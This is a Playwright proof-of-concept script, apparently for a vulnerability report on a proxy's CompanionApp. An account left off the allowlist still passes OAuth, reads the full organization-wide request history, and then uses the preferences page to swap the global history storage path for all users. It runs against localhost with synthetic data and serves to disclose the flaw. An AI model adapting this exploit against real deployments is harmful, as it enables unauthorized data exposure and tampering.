import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';

const baseUrl = process.env.APP_BASE_URL ?? 'http://127.0.0.1:5259';
const output = process.env.EVIDENCE_DIR ?? path.resolve('evidence');
const productDir = process.env.PRODUCT_DIR ?? '/tmp/SimpleL7Proxy';
const originalHistoryRoot = path.join(productDir, 'src', 'CompanionApp', 'data', 'history');
const replacementHistoryRoot = path.join(productDir, 'attacker-controlled-history');
fs.mkdirSync(output, { recursive: true });
fs.mkdirSync(replacementHistoryRoot, { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });

async function evidence(name, content) {
  fs.writeFileSync(path.join(output, name), content);
}

function countJsonFiles(root) {
  if (!fs.existsSync(root)) return 0;
  return fs.readdirSync(root, { recursive: true, withFileTypes: true })
    .filter(entry => entry.isFile() && entry.name.endsWith('.json')).length;
}

async function createContext(account) {
  const context = await browser.newContext({
    viewport: { width: 1440, height: 900 },
    deviceScaleFactor: 1,
    ignoreHTTPSErrors: true,
  });
  await context.addCookies([{
    name: 'research_account',
    value: account,
    url: 'http://127.0.0.1:7001/',
    sameSite: 'Lax',
  }]);
  return context;
}

async function authorizeIntoHistory(context, expectedLogin, captureStart = false) {
  const page = await context.newPage();
  await page.goto(`${baseUrl}/history`, { waitUntil: 'domcontentloaded' });
  await page.waitForURL(url => url.hostname === '127.0.0.1' && url.port === '7001');
  await page.getByRole('heading', { name: 'Authorize CompanionApp' }).waitFor();
  await page.getByText(expectedLogin, { exact: true }).waitFor();
  if (captureStart) {
    await page.screenshot({ path: path.join(output, '01-start.png'), fullPage: true });
  }
  await page.getByRole('button', { name: 'Authorize application' }).click();
  await page.waitForURL('**/history', { timeout: 30_000 });
  await page.getByRole('heading', { name: 'History' }).waitFor();
  return page;
}

async function openFirstHistoryDetails(page) {
  const rows = page.locator('tr.request-detail-row');
  if (await rows.count() < 1) throw new Error('No history row was available.');

  await page.waitForFunction(() => {
    const root = document.querySelector('.table-responsive');
    return Boolean(window.requestDetailsPopup && root && root._requestDetailsPopupRegistered === true);
  }, null, { timeout: 15_000 });

  const firstRow = rows.first();
  await firstRow.scrollIntoViewIfNeeded();
  await firstRow.evaluate(row => {
    const rect = row.getBoundingClientRect();
    row.dispatchEvent(new MouseEvent('click', {
      bubbles: true,
      cancelable: true,
      clientX: rect.left + Math.min(40, rect.width / 2),
      clientY: rect.top + Math.min(20, rect.height / 2),
      view: window,
    }));
  });

  const details = firstRow.locator('.request-details-panel');
  const handle = await details.elementHandle();
  if (!handle) throw new Error('History details panel was not rendered.');
  await page.waitForFunction(
    panel => panel instanceof HTMLElement && getComputedStyle(panel).display !== 'none',
    handle,
    { timeout: 10_000 },
  );
  return details;
}

try {
  const originalFilesBefore = countJsonFiles(originalHistoryRoot);
  const replacementFilesBefore = countJsonFiles(replacementHistoryRoot);
  if (originalFilesBefore !== 25 || replacementFilesBefore !== 0) {
    throw new Error(`Unexpected initial storage state: original=${originalFilesBefore}, replacement=${replacementFilesBefore}`);
  }

  // Matched positive control: an allowlisted operator can see the original shared history.
  const approvedBeforeContext = await createContext('approved');
  const approvedBeforePage = await authorizeIntoHistory(approvedBeforeContext, 'approved-operator');
  await approvedBeforePage.getByText('25 requests').waitFor();
  await evidence('approved-before.html', await approvedBeforePage.content());
  await evidence('approved-before-cookies.json', JSON.stringify(await approvedBeforeContext.cookies(), null, 2));
  await approvedBeforeContext.close();

  // START: ordinary OAuth surface for an account excluded from the application allowlist.
  const attackerContext = await createContext('outsider');
  const attackerPage = await authorizeIntoHistory(attackerContext, 'outsider-researcher', true);
  await attackerPage.getByText('25 requests').waitFor();

  const cookies = await attackerContext.cookies();
  await evidence('attacker-authenticated-cookies.json', JSON.stringify(cookies, null, 2));
  const authCookie = cookies.find(cookie => cookie.name.includes('CompanionAppCookie'));
  if (!authCookie) throw new Error('Rejected identity did not receive the CompanionApp authentication cookie.');

  // EXPLOIT: the rejected identity reads the complete shared request/response body.
  const details = await openFirstHistoryDetails(attackerPage);
  const detailsText = await details.innerText();
  if (!detailsText.includes('SYNTHETIC_ORG_EXPORT_') || !detailsText.includes('organization-wide')) {
    throw new Error('The complete organization-wide history record was not exposed.');
  }
  await attackerPage.screenshot({ path: path.join(output, '02-exploit.png'), fullPage: true });
  await evidence('exposed-history-details.txt', detailsText);

  // RESULT: use the product's own authenticated User Preferences page to replace
  // the singleton history target with an empty attacker-selected directory.
  await attackerPage.goto(`${baseUrl}/user-preferences`, { waitUntil: 'networkidle' });
  await attackerPage.getByRole('heading', { name: 'User Preferences' }).waitFor();

  const storageMode = attackerPage.locator('select.form-select').first();
  await storageMode.selectOption('Disk');
  const pathInput = attackerPage.getByText('Path', { exact: true }).locator('..').locator('input');
  await pathInput.fill(replacementHistoryRoot);
  await attackerPage.getByRole('button', { name: 'Save settings' }).click();
  await attackerPage.getByText('History settings applied and refreshed.').waitFor();
  await attackerPage.getByText(replacementHistoryRoot, { exact: true }).waitFor();

  await attackerPage.goto(`${baseUrl}/history`, { waitUntil: 'networkidle' });
  await attackerPage.getByText('No requests have been saved yet.').waitFor();
  await attackerPage.screenshot({ path: path.join(output, '03-result.png'), fullPage: true });
  await evidence('attacker-result-page.html', await attackerPage.content());

  const originalFilesAfter = countJsonFiles(originalHistoryRoot);
  const replacementFilesAfter = countJsonFiles(replacementHistoryRoot);
  if (originalFilesAfter !== 25 || replacementFilesAfter !== 0) {
    throw new Error(`Unexpected post-mutation storage state: original=${originalFilesAfter}, replacement=${replacementFilesAfter}`);
  }
  await attackerContext.close();

  // Independent receiver control: a fresh allowlisted operator now sees the
  // globally changed singleton state, despite having no attacker preference cookie.
  const approvedAfterContext = await createContext('approved');
  const approvedAfterPage = await authorizeIntoHistory(approvedAfterContext, 'approved-operator');
  await approvedAfterPage.getByText('No requests have been saved yet.').waitFor();
  await evidence('approved-after.html', await approvedAfterPage.content());
  await evidence('approved-after-cookies.json', JSON.stringify(await approvedAfterContext.cookies(), null, 2));
  await approvedAfterContext.close();

  await evidence('result.txt', [
    'REJECTED_IDENTITY=outsider-researcher',
    'APPLICATION_ALLOWLIST=approved-operator',
    `AUTH_COOKIE_NAME=${authCookie.name}`,
    'AUTH_COOKIE_ISSUED=true',
    'HISTORY_RECORDS_EXPOSED=25',
    'FULL_RECORD_BODY_EXPOSED=true',
    `ORIGINAL_HISTORY_FILES_BEFORE=${originalFilesBefore}`,
    `ORIGINAL_HISTORY_FILES_AFTER=${originalFilesAfter}`,
    `REPLACEMENT_HISTORY_FILES_AFTER=${replacementFilesAfter}`,
    `ATTACKER_SELECTED_HISTORY_PATH=${replacementHistoryRoot}`,
    'APPROVED_OPERATOR_RECORDS_BEFORE=25',
    'APPROVED_OPERATOR_RECORDS_AFTER=0',
    'GLOBAL_HISTORY_TARGET_CHANGED=true',
    'PRODUCT_INTEGRATION_GATE=PASS',
  ].join('\n') + '\n');
} finally {
  await browser.close();
}
